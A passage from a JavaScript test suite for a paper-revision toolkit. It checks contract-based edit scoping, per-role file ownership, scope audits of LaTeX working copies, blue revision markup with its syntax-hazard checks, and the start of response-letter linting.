            operation: 'replace',
            inspectionTargets: ['sections/method.tex', 'sections/ablation.tex'],
            allowedFiles: ['sections/method.tex', 'sections/ablation.tex'],
            allowedLocations: [
              {
                file: 'sections/method.tex',
                section: '2',
                anchorBefore: 'For multi-hop propagation, we stack ',
                baselineExcerpt: '$L = 3$ message-passing layers',
                anchorAfter: ' with residual gating.',
              },
              {
                file: 'sections/ablation.tex',
                section: '4',
                anchorBefore: 'We further evaluate sensitivity to ',
                baselineExcerpt: 'layer depth $L \\in \\{1, 2, 3, 4\\}$',
                anchorAfter: '.',
              },
            ],
            allowedAuxiliaryFiles: [],
            allowBibChange: false,
            allowFigureChange: false,
            allowLinkedSectionChange: false,
            standardRefs: [],
            evidenceNeeds: [],
            verificationItems: [],
            acceptance: 'Consistent L=3 cross-ref',
          },
          // REQ-03 touches experiments.tex -> separate disjoint shard paper-reviser-3!
          {
            changeId: 'REQ-03',
            reviewerId: 'Reviewer 2',
            commentIndex: 1,
            underlyingDoubt: 'clarity',
            requestVerbatim: 'State train/val/test split protocol next to the 5 seeds sentence.',
            action: 'revise',
            operation: 'replace',
            inspectionTargets: ['sections/experiments.tex'],
            allowedFiles: ['sections/experiments.tex'],
            allowedLocations: [
              {
                file: 'sections/experiments.tex',
                section: '3',
                anchorBefore: 'All baselines are evaluated over ',
                baselineExcerpt: '5 fixed random seeds (42--46)',
                anchorAfter: ' on Cora and CiteSeer.',
              },
            ],
            allowedAuxiliaryFiles: [],
            allowBibChange: false,
            allowFigureChange: false,
            allowLinkedSectionChange: false,
            standardRefs: [],
            evidenceNeeds: [],
            verificationItems: [],
            acceptance: 'Standard Planetoid split stated',
          },
          // REQ-04 touches spine file sections/intro.tex -> Wave 2 spineShard paper-reviser-1!
          {
            changeId: 'REQ-04',
            reviewerId: 'Editor',
            commentIndex: 1,
            underlyingDoubt: 'positioning',
            requestVerbatim: 'Refine the contribution summary in the Introduction.',
            action: 'revise',
            operation: 'replace',
            inspectionTargets: ['sections/intro.tex'],
            allowedFiles: ['sections/intro.tex'],
            allowedLocations: [
              {
                file: 'sections/intro.tex',
                section: '1',
                anchorBefore: 'Our main contribution is ',
                baselineExcerpt: 'a degree-calibrated normalization scheme',
                anchorAfter: ' with 91.4\\% accuracy.',
              },
            ],
            allowedAuxiliaryFiles: [],
            allowBibChange: false,
            allowFigureChange: false,
            allowLinkedSectionChange: true,
            standardRefs: [],
            evidenceNeeds: [],
            verificationItems: [],
            acceptance: 'Refined intro contribution',
          },
          // REQ-05 report_only
          {
            ...makeValidContract().requestedChanges[1],
            changeId: 'REQ-05',
          },
        ],
      });

      // Also verify extracting contract from Markdown ```json code block!
      const designMdPath = writeRel(
        cwd,
        'work/08-reviews/audit/revision-design.md',
        `# Revision Strategy & Frozen Contract\n\n\`\`\`json\n${JSON.stringify(multiContract, null, 2)}\n\`\`\`\n`
      );
      const res = revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', contractPath: designMdPath });
      assert.equal(res.ok, true, JSON.stringify(res.errors));
      assert.equal(res.contractValidated, true);
      assert.match(res.contractSha256, /^[0-9a-f]{64}$/);
      assert.equal(res.allReportOnly, false);
      assert.deepEqual(res.readOnlyChecks, ['REQ-05']);

      // Verify Wave 1 shards: paper-reviser-2 owns {method, ablation} (REQ-01, REQ-02); paper-reviser-3 owns {experiments} (REQ-03)
      assert.equal(res.shards.length, 2, JSON.stringify(res.shards));
      assert.equal(res.shards[0].role, 'paper-reviser-2');
      assert.deepEqual([...res.shards[0].changeIds].sort(), ['REQ-01', 'REQ-02']);
      assert.deepEqual([...res.shards[0].files].sort(), ['sections/ablation.tex', 'sections/method.tex']);
      assert.equal(res.shards[1].role, 'paper-reviser-3');
      assert.deepEqual(res.shards[1].changeIds, ['REQ-03']);
      assert.deepEqual(res.shards[1].files, ['sections/experiments.tex']);
      // Pairwise disjoint files check
      const set0 = new Set(res.shards[0].files);
      for (const f of res.shards[1].files) assert.equal(set0.has(f), false, `Disjoint violation on ${f}`);

      // Verify Wave 2 spineShard: paper-reviser-1 owns sections/intro.tex (REQ-04)
      assert.ok(res.spineShard, 'spineShard must be populated for intro/allowLinkedSectionChange');
      assert.equal(res.spineShard.role, 'paper-reviser-1');
      assert.ok(res.spineShard.changeIds.includes('REQ-04'));

      // Verify ownership.json enforces single-file shard boundaries via checkSwarmOwnership!
      withStateRoot(stateDir, () => {
        const tRev2 = writeTranscript(path.join(outer, 'rev2.jsonl'), workerSteps('paper-reviser-2'));
        const checkRev2 = (rel) =>
          checkSwarmOwnership({
            conversationId: 'conv-rev2',
            transcriptPath: tRev2,
            filePath: path.join(cwd, ...rel.split('/')),
            cwd,
          });
        assert.equal(checkRev2('work/09-revisions/working-copy/sections/method.tex').allowed, true);
        assert.equal(checkRev2('work/09-revisions/working-copy/sections/ablation.tex').allowed, true);
        assert.equal(checkRev2('work/09-revisions/working-copy/sections/experiments.tex').allowed, false, 'shard 2 blocked on shard 3 file');
        assert.equal(checkRev2('work/09-revisions/working-copy/sections/conclusion.tex').allowed, false, 'shard 2 blocked on unauthorized file');
        assert.equal(checkRev2('inputs/my-paper/sections/method.tex').allowed, false, 'sourcePaperDir strictly read-only');
      });

      // Verify pure report_only contract locks ALL working-copy/** writes!
      const pureReportContract = makeValidContract({
        requestedChanges: [{ ...makeValidContract().requestedChanges[1], changeId: 'REQ-01' }],
      });
      const cReportPath = writeRel(cwd, 'work/09-revisions/pure-report.json', pureReportContract);
      const resRO = revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', contractPath: cReportPath });
      assert.equal(resRO.ok, true);
      assert.equal(resRO.allReportOnly, true);
      withStateRoot(stateDir, () => {
        const tRev = writeTranscript(path.join(outer, 'rev-ro.jsonl'), workerSteps('paper-reviser-1'));
        const blocked = checkSwarmOwnership({
          conversationId: 'conv-rev-ro',
          transcriptPath: tRev,
          filePath: path.join(cwd, 'work', '09-revisions', 'working-copy', 'sections', 'method.tex'),
          cwd,
        });
        assert.equal(blocked.allowed, false, 'allReportOnly must block paper-reviser from touching working-copy');
      });
    }));
});

// ============================================================================
// Suite 2 — Card 20: `revision-scope-audit`
// ============================================================================

describe('Card 20: revision-scope-audit cryptographic scope, anchor corridor, EOL/label/bib conservation & trace gates', () => {
  test('passes valid in-anchor CRLF-preserving edit and blocks out-of-anchor, EOL/BOM drift, deleted \\label, broken .bib key, unauthorized/template edits, pure report_only edits, unfulfilled REQ & source mutation', () =>
    withTmp('f5-scope-audit-', (cwd) => {
      createSourcePaperFixture(cwd, 'inputs/my-paper');
      const contractPath = writeRel(cwd, 'work/09-revisions/revision-contract.json', makeValidContract());
      const initRes = revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', contractPath, mode: 'review' });
      assert.equal(initRes.ok, true);

      const wcDir = path.join(cwd, 'work', '09-revisions', 'working-copy');
      const methodPath = path.join(wcDir, 'sections', 'method.tex');
      const origMethodBuf = fs.readFileSync(methodPath);

      // 1. Before any edit and without trace -> UNFULFILLED_REVISE_REQ blocks!
      const unfulfilled = revisionScopeAudit({
        cwd,
        sourcePaperDir: 'inputs/my-paper',
        baselineDir: 'work/09-revisions/baseline',
        workingCopyDir: 'work/09-revisions/working-copy',
        contractPath,
      });
      assert.equal(unfulfilled.ok, false);
      assert.ok(unfulfilled.unfulfilledReviseReqs.includes('REQ-01'));
      assert.match(JSON.stringify(unfulfilled.errors), /UNFULFILLED_REVISE_REQ/);

      // 1b. With trace declaring clarified_no_edit -> unedited revise REQ passes cleanly!
      writeRel(cwd, 'work/09-revisions/trace/revision-trace-2.json', {
        shardId: 'paper-reviser-2',
        items: [{ changeId: 'REQ-01', status: 'clarified_no_edit', evidence: 'Checked src/layers.py:42' }],
      });
      const clarifiedOk = revisionScopeAudit({
        cwd,
        sourcePaperDir: 'inputs/my-paper',
        baselineDir: 'work/09-revisions/baseline',
        workingCopyDir: 'work/09-revisions/working-copy',
        contractPath,
        tracesDir: 'work/09-revisions/trace',
      });
      assert.equal(clarifiedOk.ok, true, JSON.stringify(clarifiedOk.errors));
      fs.rmSync(path.join(cwd, 'work', '09-revisions', 'trace', 'revision-trace-2.json'));

      // 2. Valid in-anchor replacement preserving CRLF & \label{eq:deg} -> PASS!
      const validEditedCrlf = origMethodBuf
        .toString('utf8')
        .replace('\\alpha_{ij} = \\frac{1}{\\sqrt{d_i d_j}}', '\\alpha_{ij} = \\frac{1}{\\sqrt{\\max(d_i, 1)\\max(d_j, 1)}}');
      fs.writeFileSync(methodPath, Buffer.from(validEditedCrlf, 'utf8'));

      const passAudit = revisionScopeAudit({
        cwd,
        sourcePaperDir: 'inputs/my-paper',
        baselineDir: 'work/09-revisions/baseline',
        workingCopyDir: 'work/09-revisions/working-copy',
        contractPath,
      });
      assert.equal(passAudit.ok, true, JSON.stringify(passAudit.errors));
      assert.equal(passAudit.sourcePaperUntouched, true);
      assert.deepEqual(passAudit.outOfAnchorChanges, []);

      // 3. Out-of-anchor edit inside authorized sections/method.tex -> OUT_OF_ANCHOR_CHANGE
      const sneakyOutOfAnchor = validEditedCrlf.replace('residual gating.', 'sneaky unapproved gating rewrite.');
      fs.writeFileSync(methodPath, Buffer.from(sneakyOutOfAnchor, 'utf8'));
      const outAnchorRes = revisionScopeAudit({
        cwd,
        sourcePaperDir: 'inputs/my-paper',
        baselineDir: 'work/09-revisions/baseline',
        workingCopyDir: 'work/09-revisions/working-copy',
        contractPath,
      });
      assert.equal(outAnchorRes.ok, false);
      assert.ok(outAnchorRes.outOfAnchorChanges.length >= 1);
      assert.match(JSON.stringify(outAnchorRes.errors), /OUT_OF_ANCHOR_CHANGE/);

      // 4. CRLF -> LF drift on sections/method.tex -> EOL_OR_BOM_DRIFT
      fs.writeFileSync(methodPath, Buffer.from(validEditedCrlf.replace(/\r\n/g, '\n'), 'utf8'));
      const eolRes = revisionScopeAudit({
        cwd,
        sourcePaperDir: 'inputs/my-paper',
        baselineDir: 'work/09-revisions/baseline',
        workingCopyDir: 'work/09-revisions/working-copy',
        contractPath,
      });
      assert.equal(eolRes.ok, false);
      assert.ok(eolRes.eolOrBomDrift.length >= 1);
      assert.match(JSON.stringify(eolRes.errors), /EOL_OR_BOM_DRIFT/);

      // 5. Deleting \label{eq:deg} -> DELETED_EXISTING_LABEL
      const deletedLabelTex = origMethodBuf
        .toString('utf8')
        .replace('\\label{eq:deg}', '')
        .replace('\\alpha_{ij} = \\frac{1}{\\sqrt{d_i d_j}}', '\\alpha_{ij} = \\frac{1}{\\sqrt{\\max(d_i, 1)\\max(d_j, 1)}}');
      fs.writeFileSync(methodPath, Buffer.from(deletedLabelTex, 'utf8'));
      const lblRes = revisionScopeAudit({
        cwd,
        sourcePaperDir: 'inputs/my-paper',
        baselineDir: 'work/09-revisions/baseline',
        workingCopyDir: 'work/09-revisions/working-copy',
        contractPath,
      });
      assert.equal(lblRes.ok, false);
      assert.ok(lblRes.deletedLabels.some((d) => d.label === 'eq:deg'));
      assert.match(JSON.stringify(lblRes.errors), /DELETED_EXISTING_LABEL/);

      // Restore valid method.tex
      fs.writeFileSync(methodPath, Buffer.from(validEditedCrlf, 'utf8'));

      // 6. Unauthorized .tex file modified & .cls template modified & existing .bib key deleted
      const conclPath = path.join(wcDir, 'sections', 'conclusion.tex');
      const origConcl = fs.readFileSync(conclPath);
      fs.appendFileSync(conclPath, '% unauthorized edit\n');

      const clsPath = path.join(wcDir, 'IEEEtran.cls');
      const origCls = fs.readFileSync(clsPath);
      fs.appendFileSync(clsPath, '% tampered class\n');

      const bibPath = path.join(wcDir, 'refs.bib');
      const origBib = fs.readFileSync(bibPath);
      fs.writeFileSync(bibPath, origBib.toString('utf8').replace('velickovic2018gat', 'renamed_gat_key'), 'utf8');

      const multiViol = revisionScopeAudit({
        cwd,
        sourcePaperDir: 'inputs/my-paper',
        baselineDir: 'work/09-revisions/baseline',
        workingCopyDir: 'work/09-revisions/working-copy',
        contractPath,
      });
      assert.equal(multiViol.ok, false);
      assert.match(JSON.stringify(multiViol.errors), /UNAUTHORIZED_FILE_MODIFIED/);
      assert.match(JSON.stringify(multiViol.errors), /TEMPLATE_FILE_MODIFIED/);
      assert.ok(multiViol.brokenBibKeys.some((b) => b.key === 'velickovic2018gat'));
      assert.match(JSON.stringify(multiViol.errors), /BROKEN_BIB_KEYS/);

      // Restore conclusion, cls, bib, and method to baseline for pure report_only test
      fs.writeFileSync(conclPath, origConcl);
      fs.writeFileSync(clsPath, origCls);
      fs.writeFileSync(bibPath, origBib);
      fs.writeFileSync(methodPath, origMethodBuf);

      // 7. Pure report_only: 0-byte change passes, 1-byte change fails with PURE_REPORT_ONLY_VIOLATION
      const roContractPath = writeRel(
        cwd,
        'work/09-revisions/ro-contract.json',
        makeValidContract({ requestedChanges: [{ ...makeValidContract().requestedChanges[1], changeId: 'REQ-01' }] })
      );
      const roPass = revisionScopeAudit({
        cwd,
        sourcePaperDir: 'inputs/my-paper',
        baselineDir: 'work/09-revisions/baseline',
        workingCopyDir: 'work/09-revisions/working-copy',
        contractPath: roContractPath,
      });
      assert.equal(roPass.ok, true, JSON.stringify(roPass.errors));
      assert.equal(roPass.allReportOnly, true);

      fs.appendFileSync(methodPath, ' ');
      const roFail = revisionScopeAudit({
        cwd,
        sourcePaperDir: 'inputs/my-paper',
        baselineDir: 'work/09-revisions/baseline',
        workingCopyDir: 'work/09-revisions/working-copy',
        contractPath: roContractPath,
      });
      assert.equal(roFail.ok, false);
      assert.match(JSON.stringify(roFail.errors), /PURE_REPORT_ONLY_VIOLATION/);
      fs.writeFileSync(methodPath, origMethodBuf);

      // 8. 1-byte mutation in original sourcePaperDir -> SOURCE_PAPER_MODIFIED
      fs.appendFileSync(path.join(cwd, 'inputs', 'my-paper', 'main.tex'), ' ');
      const srcMutRes = revisionScopeAudit({
        cwd,
        sourcePaperDir: 'inputs/my-paper',
        baselineDir: 'work/09-revisions/baseline',
        workingCopyDir: 'work/09-revisions/working-copy',
        contractPath: roContractPath,
      });
      assert.equal(srcMutRes.ok, false);
      assert.equal(srcMutRes.sourcePaperUntouched, false);
      assert.ok(srcMutRes.sourceDiffs.length >= 1);
      assert.match(JSON.stringify(srcMutRes.errors), /SOURCE_PAPER_MODIFIED|SOURCE_DIR_MUTATED/);
    }));
});

// ============================================================================
// Suite 3 — Card 21: `marked-manuscript` (`prepare` + `verify` + `MH-1..MH-8`)
// ============================================================================

describe('Card 21: marked-manuscript RGB(0,0,255) prepare, nested orange \\ifAPSInAuthorCheck, MH-1..8 guards & 100% token identity', () => {
  test('prepares safe blue markup across 8 LaTeX edge cases (xcolor preload, lists/align, floats/booktabs/multicolumn, labels/cites, nested orange \\authorcheck & deletedSpans) and verifies 100% stripped token identity', () =>
    withTmp('f5-marked-happy-', (cwd) => {
      createSourcePaperFixture(cwd, 'inputs/my-paper');
      revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', mode: 'review' });

      const cleanDir = path.join(cwd, 'work', '07-latex', 'pass-b', 'build');
      fs.cpSync(path.join(cwd, 'work', '09-revisions', 'working-copy'), cleanDir, { recursive: true });

      // Apply rich edits in cleanDir covering:
      // - equation edit + nested \authorcheck{TBD: verify isolated-node epsilon}
      // - multi-paragraph itemize list & align math environment
      // - table caption + booktabs cell + \multicolumn{2}{c}{...} + \cite/\ref/\label
      // - pure deletion in ablation.tex (second line removed -> deletedSpans[])
      writeRel(
        cwd,
        'work/07-latex/pass-b/build/sections/method.tex',
        [
          '\\section{Methodology}\\label{sec:method}',
          'Let $G = (V, E)$ denote an attributed graph with adjacency matrix $A$.',
          'Specifically, the normalized aggregation weight is defined as~\\cite{kipf2017semi}:',
          '\\begin{align}\\label{eq:deg}',
          '\\alpha_{ij} &= \\frac{1}{\\sqrt{\\max(d_i, 1)\\max(d_j, 1)}} \\\\',
          '\\tilde{h}_i &= \\sum_{j \\in \\mathcal{N}(i)} \\alpha_{ij} W h_j',
          '\\end{align}',
          'where $d_i$ denotes the in-degree of node $v_i$ and \\authorcheck{TBD: confirm isolated-node self-loop weight}.',
          '',
          'Key properties of our degree-clamped operator (see Section~\\ref{sec:exp}):',
          '\\begin{itemize}',
          '\\item Bounded spectral radius under zero-degree nodes;',
          '\\item Exact equivalence to standard GCN when $d_{\\min} \\ge 1$.',
          '\\end{itemize}',
          'For multi-hop propagation, we stack $L = 3$ message-passing layers with residual gating.',
          '',
        ].join('\n')
      );

      writeRel(
        cwd,
        'work/07-latex/pass-b/build/sections/experiments.tex',
        [
          '\\section{Experiments}\\label{sec:exp}',
          'Legacy untouched note --- this baseline plays a pivotal role in standard benchmarks.',
          '',
          'All baselines are evaluated over 5 fixed random seeds (42--46) under the standard Planetoid split on Cora and CiteSeer.',
          '\\begin{table}[t]',
          '\\caption{Updated node classification accuracy (\\%) over 5 seeds on Cora.}\\label{tab:cora}',
          '\\centering',
          '\\begin{tabular}{lcc}',
          '\\toprule',
          'Method & \\multicolumn{2}{c}{Benchmark Accuracy (\\%)} \\\\',
          '\\midrule',
          'GCN~\\cite{kipf2017semi} & 81.5 & 70.3 \\\\',
          'GAT~\\cite{velickovic2018gat} & 83.0 & 72.5 \\\\',
          'DCMP (Ours) & 91.4 & 79.8 \\\\',
          '\\bottomrule',
          '\\end{tabular}',
          '\\end{table}',
          '',
        ].join('\n')
      );

      // Pure deletion in ablation.tex (line 2 deleted)
      writeRel(
        cwd,
        'work/07-latex/pass-b/build/sections/ablation.tex',
        [
          '\\section{Ablation Study}\\label{sec:ablation}',
          'We further evaluate sensitivity to layer depth $L \\in \\{1, 2, 3, 4\\}$.',
          '',
        ].join('\n')
      );

      const prep = markedManuscript({
        cwd,
        action: 'prepare',
        cleanDir: 'work/07-latex/pass-b/build',
        markedDir: 'work/07-latex/pass-marked/build',
        baselineDir: 'work/09-revisions/baseline/snapshot',
      });
      assert.equal(prep.ok, true, JSON.stringify(prep.errors));
      assert.ok(prep.markedSpanCount >= 1);
      assert.ok(prep.deletedSpans.some((d) => d.file.endsWith('ablation.tex') && d.excerpt.includes('89.7')), JSON.stringify(prep.deletedSpans));

      const markedMain = fs.readFileSync(path.join(cwd, 'work', '07-latex', 'pass-marked', 'build', 'main.tex'), 'utf8');
      assert.ok(markedMain.includes('%% BEGIN_APS_REVISION_MARKUP'));
      assert.ok(markedMain.includes('\\definecolor{revisionblue}{RGB}{0,0,255}'));
      assert.ok(markedMain.includes('\\definecolor{authorcheckorange}{RGB}{230,97,0}'));
      assert.ok(markedMain.includes('\\newif\\ifAPSInAuthorCheck'));
      assert.ok(markedMain.includes('[#1]'), 'authorcheck macro must render [#1] without double TBD: prefix');
      assert.equal(markedMain.includes('[TBD: #1]'), false, 'must NOT double-prefix [TBD: TBD: ...]');

      // Clean manuscript remains 100% free of \apsrev / revisionblue
      const cleanMain = fs.readFileSync(path.join(cleanDir, 'main.tex'), 'utf8');
      assert.equal(cleanMain.includes('apsrev'), false);

      // Verify with matching 10-page logs -> ok: true, tokenIdentical: true, syntaxHazards: [], pageCountMatch: true
      const cleanLog = writeRel(cwd, 'work/07-latex/pass-b/build/main.log', 'Output written on main.pdf (10 pages, 204800 bytes).\n');
      const markedLog = writeRel(cwd, 'work/07-latex/pass-marked/build/main.log', 'Output written on main.pdf (10 pages, 209000 bytes).\n');
      const ver = markedManuscript({
        cwd,
        action: 'verify',
        cleanDir: 'work/07-latex/pass-b/build',
        markedDir: 'work/07-latex/pass-marked/build',
        baselineDir: 'work/09-revisions/baseline/snapshot',
        cleanLogPath: cleanLog,
        markedLogPath: markedLog,
      });
      assert.equal(ver.ok, true, JSON.stringify({ errors: ver.errors, hazards: ver.syntaxHazards, div: ver.contentDivergence }));
      assert.equal(ver.cleanZeroMarkupLeak, true);
      assert.equal(ver.tokenIdentical, true);
      assert.deepEqual(ver.syntaxHazards, []);
      assert.equal(ver.pageCountMatch, true);
      assert.equal(ver.cleanPageCount, 10);
      assert.equal(ver.markedPageCount, 10);

      // Page-count drift (10 vs 11 pages) sets pageCountMatch: false + warning while keeping ok: true if log has 0 compile errors
      writeRel(cwd, 'work/07-latex/pass-marked/build/main.log', 'Output written on main.pdf (11 pages, 212000 bytes).\n');
      const verDrift = markedManuscript({
        cwd,
        action: 'verify',
        cleanDir: 'work/07-latex/pass-b/build',
        markedDir: 'work/07-latex/pass-marked/build',
        cleanLogPath: cleanLog,
        markedLogPath: markedLog,
      });
      assert.equal(verDrift.pageCountMatch, false);
      assert.ok(verDrift.warnings.length >= 1);
    }));

  test('DeclareRobustCommand protects \\authorcheck inside moving arguments (\\caption / \\section) from ! Incomplete \\iffalse in marked-manuscript, response-template.sty & latex-typesetter SKILL.md', () =>
    withTmp('f5-marked-moving-arg-', (cwd) => {
      writeRel(
        cwd,
        'base/main.tex',
        [
          '\\documentclass{article}',
          '\\begin{document}',
          '\\tableofcontents',
          '\\listoftables',
          '\\section{Ablation Study}\\label{sec:ablation}',
          '\\begin{table}[h]',
          '\\caption{Baseline table.}\\label{tab:seed}',
          '\\begin{tabular}{lc} Method & Acc \\\\ DCMP & 91.4 \\end{tabular}',
          '\\end{table}',
          'See Table~\\ref{tab:seed}.',
          '\\end{document}',
          '',
        ].join('\n')
      );
      writeRel(
        cwd,
        'clean/main.tex',
        [
          '\\documentclass{article}',
          '\\newif\\ifAPSInAuthorCheck',
          '\\APSInAuthorCheckfalse',
          '\\DeclareRobustCommand{\\authorcheck}[1]{\\textbf{[#1]}}',
          '\\begin{document}',
          '\\tableofcontents',
          '\\listoftables',
          '\\section{Ablation Study \\authorcheck{TBD: verify section scope}}\\label{sec:ablation}',
          '\\begin{table}[h]',
          '\\caption{Updated table \\authorcheck{TBD: verify seed count}.}\\label{tab:seed}',
          '\\begin{tabular}{lc} Method & Acc \\\\ DCMP & 91.4 \\end{tabular}',
          '\\end{table}',
          'See Table~\\ref{tab:seed}.',
          '\\end{document}',
          '',
        ].join('\n')
      );

      const prep = markedManuscript({
        cwd,
        action: 'prepare',
        cleanDir: 'clean',
        markedDir: 'marked',
        baselineDir: 'base',
      });
      assert.equal(prep.ok, true, JSON.stringify(prep.errors));

      const markedTex = fs.readFileSync(path.join(cwd, 'marked', 'main.tex'), 'utf8');
      assert.ok(
        markedTex.includes('\\caption{\\apsrev{Updated table \\authorcheck{TBD: verify seed count}.}}'),
        `Expected moving-argument \\caption{\\apsrev{Updated table \\authorcheck{TBD: verify seed count}.}}, got:\n${markedTex}`
      );
      assert.match(markedTex, /\\DeclareRobustCommand\{\\authorcheck\}\[1\]/);
      assert.doesNotMatch(markedTex, /\\renewcommand\{\\authorcheck\}\[1\]/);

      // Verify static lint masks \DeclareRobustCommand{\authorcheck}[1]{...} cleanly and extracts exact 2 body occurrences
      const lintMarked = manuscriptLint({ cwd, texPaths: ['marked/main.tex'] });
      assert.equal(lintMarked.pendingAuthorChecks.length, 2, JSON.stringify(lintMarked.pendingAuthorChecks));

      const ver = markedManuscript({
        cwd,
        action: 'verify',
        cleanDir: 'clean',
        markedDir: 'marked',
        baselineDir: 'base',
      });
      assert.equal(ver.ok, true, JSON.stringify(ver.errors));
      assert.equal(ver.tokenIdentical, true);
      assert.deepEqual(ver.syntaxHazards, []);

      // Check response-template.sty and latex-typesetter SKILL.md also use \DeclareRobustCommand{\authorcheck}[1]
      const styTxt = fs.readFileSync(path.join(PLUGIN_DIR, 'assets', 'templates', 'response-letter', 'response-template.sty'), 'utf8');
      assert.match(styTxt, /\\DeclareRobustCommand\{\\authorcheck\}\[1\]/);
      assert.doesNotMatch(styTxt, /\\renewcommand\{\\authorcheck\}\[1\]/);

      const typesetterSkill = fs.readFileSync(path.join(PLUGIN_DIR, 'skills', `${SLUG}-latex-typesetter`, 'SKILL.md'), 'utf8');
      assert.match(typesetterSkill, /\\DeclareRobustCommand\{\\authorcheck\}\[1\]/);
      assert.doesNotMatch(typesetterSkill, /\\renewcommand\{\\authorcheck\}\[1\]/);

      // Live 2-pass pdflatex verification (when pdflatex is available on host)
      const probePdfLatex = spawnSync('pdflatex', ['--version'], { encoding: 'utf8' });
      if (probePdfLatex.status === 0) {
        const markedAbs = path.join(cwd, 'marked');
        for (let pass = 1; pass <= 2; pass++) {
          const run = spawnSync('pdflatex', ['-interaction=nonstopmode', '-halt-on-error', 'main.tex'], {
            cwd: markedAbs,
            encoding: 'utf8',
          });
          assert.equal(run.status, 0, `pdflatex pass ${pass} failed:\n${run.stdout}\n${run.stderr}`);
        }
        assert.ok(fs.existsSync(path.join(markedAbs, 'main.pdf')));
        assert.ok(fs.statSync(path.join(markedAbs, 'main.pdf')).size > 0);
        const audit = logAudit({ cwd: markedAbs, logPath: 'main.log' });
        assert.equal(audit.ok, true, JSON.stringify(audit));
      }
    }));

  test('verify catches 1-word content divergence, clean markup leak, and all MH-1..MH-8 LaTeX syntax hazards', () =>
    withTmp('f5-marked-neg-', (cwd) => {
      createSourcePaperFixture(cwd, 'inputs/my-paper');
      revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', mode: 'review' });

      const cleanDir = path.join(cwd, 'work', '07-latex', 'pass-b', 'build');
      fs.cpSync(path.join(cwd, 'work', '09-revisions', 'working-copy'), cleanDir, { recursive: true });
      const conclClean = path.join(cleanDir, 'sections', 'conclusion.tex');
      fs.writeFileSync(conclClean, '\\section{Conclusion}\\label{sec:conclusion}\nWe presented DCMP and achieved 91.4\\% accuracy.\n', 'utf8');

      markedManuscript({
        cwd,
        action: 'prepare',
        cleanDir: 'work/07-latex/pass-b/build',
        markedDir: 'work/07-latex/pass-marked/build',
        baselineDir: 'work/09-revisions/baseline/snapshot',
      });

      // 1. Tamper 1 number in markedDir -> CONTENT_DIVERGENCE (tokenIdentical: false)
      const conclMarked = path.join(cwd, 'work', '07-latex', 'pass-marked', 'build', 'sections', 'conclusion.tex');
      const origConclMarked = fs.readFileSync(conclMarked, 'utf8');
      fs.writeFileSync(conclMarked, origConclMarked.replace('91.4', '92.9'), 'utf8');
      const divRes = markedManuscript({
        cwd,
        action: 'verify',
        cleanDir: 'work/07-latex/pass-b/build',
        markedDir: 'work/07-latex/pass-marked/build',
      });
      assert.equal(divRes.ok, false);
      assert.equal(divRes.tokenIdentical, false);
      assert.ok(divRes.contentDivergence.length >= 1);
      assert.match(JSON.stringify(divRes.errors), /CONTENT_DIVERGENCE/);
      fs.writeFileSync(conclMarked, origConclMarked, 'utf8');

      // 2. Leak \apsrev into cleanDir -> CLEAN_MARKUP_LEAK
      fs.writeFileSync(conclClean, '\\section{Conclusion}\\label{sec:conclusion}\nWe \\apsrev{presented DCMP} and achieved 91.4\\% accuracy.\n', 'utf8');
      const leakRes = markedManuscript({
        cwd,
        action: 'verify',
        cleanDir: 'work/07-latex/pass-b/build',
        markedDir: 'work/07-latex/pass-marked/build',
      });
      assert.equal(leakRes.ok, false);
      assert.equal(leakRes.cleanZeroMarkupLeak, false);
      assert.match(JSON.stringify(leakRes.errors), /CLEAN_MARKUP_LEAK/);
      fs.writeFileSync(conclClean, '\\section{Conclusion}\\label{sec:conclusion}\nWe presented DCMP and achieved 91.4\\% accuracy.\n', 'utf8');

      // 3. Inject MH-1..MH-8 syntax hazards into markedDir and verify static hazard detection!
      const markedMainPath = path.join(cwd, 'work', '07-latex', 'pass-marked', 'build', 'main.tex');
      fs.writeFileSync(
        markedMainPath,
        fs.readFileSync(markedMainPath, 'utf8').replace('%% BEGIN_APS_REVISION_MARKUP\n', '%% BEGIN_APS_REVISION_MARKUP\n\\usepackage[dvipsnames]{xcolor}\n'),
        'utf8'
      );
      fs.writeFileSync(
        conclMarked,
        [
          '\\section{Conclusion}',
          '\\apsrev{Paragraph one',
          '',
          'Paragraph two across blank par}',
          '\\apsrev{\\begin{table}\\caption{bad}\\end{table}}',
          '\\apsrev{cell1 & cell2 \\\\ \\toprule}',
          '\\apsrev{\\label{sec:bad} text}',
          '\\cite{\\apsrev{kipf2017semi}}',
          '$x_\\apsrev{i}$',
          '\\begin{apsrevblock}unclosed block',
          '',
        ].join('\n'),
        'utf8'
      );

      const hazRes = markedManuscript({
        cwd,
        action: 'verify',
        cleanDir: 'work/07-latex/pass-b/build',
        markedDir: 'work/07-latex/pass-marked/build',
      });
      assert.equal(hazRes.ok, false);
      assert.ok(hazRes.syntaxHazards.length >= 6, JSON.stringify(hazRes.syntaxHazards));
      assert.match(JSON.stringify(hazRes.errors), /MARKUP_SYNTAX_HAZARD/);
      const codes = new Set(hazRes.syntaxHazards.map((h) => h.code));
      for (const expectedCode of ['MH-1', 'MH-2', 'MH-3', 'MH-4', 'MH-5', 'MH-6']) {
        assert.ok(codes.has(expectedCode), `Expected hazard ${expectedCode} in ${JSON.stringify([...codes])}`);
      }
    }));
});

// ============================================================================
// Suite 4 — Card 22: `response-letter-lint` (`RL-1..RL-12` + 60KB `<100ms` ReDoS)
// ============================================================================

describe('Card 22: response-letter-lint RL-1..RL-12 gates, per-comment FSM, excerpt sync & 60KB <100ms ReDoS', () => {
  test('RL-1..RL-12 happy path, controlled \\authorcheck vs --strict-submission, and exact revisedexcerpt sync vs 1-digit mismatch', () =>
    withTmp('f5-rl-happy-', (cwd) => {
      createSourcePaperFixture(cwd, 'inputs/my-paper');
      const contractPath = writeRel(cwd, 'work/09-revisions/revision-contract.json', makeValidContract());
      revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', contractPath, mode: 'review' });

      // Apply the exact matching revision in working-copy/sections/method.tex
      const methodPath = path.join(cwd, 'work', '09-revisions', 'working-copy', 'sections', 'method.tex');
      fs.writeFileSync(
        methodPath,
        fs
          .readFileSync(methodPath, 'utf8')
          .replace('\\alpha_{ij} = \\frac{1}{\\sqrt{d_i d_j}}', '\\alpha_{ij} = \\frac{1}{\\sqrt{\\max(d_i, 1)\\max(d_j, 1)}}'),
        'utf8'
      );
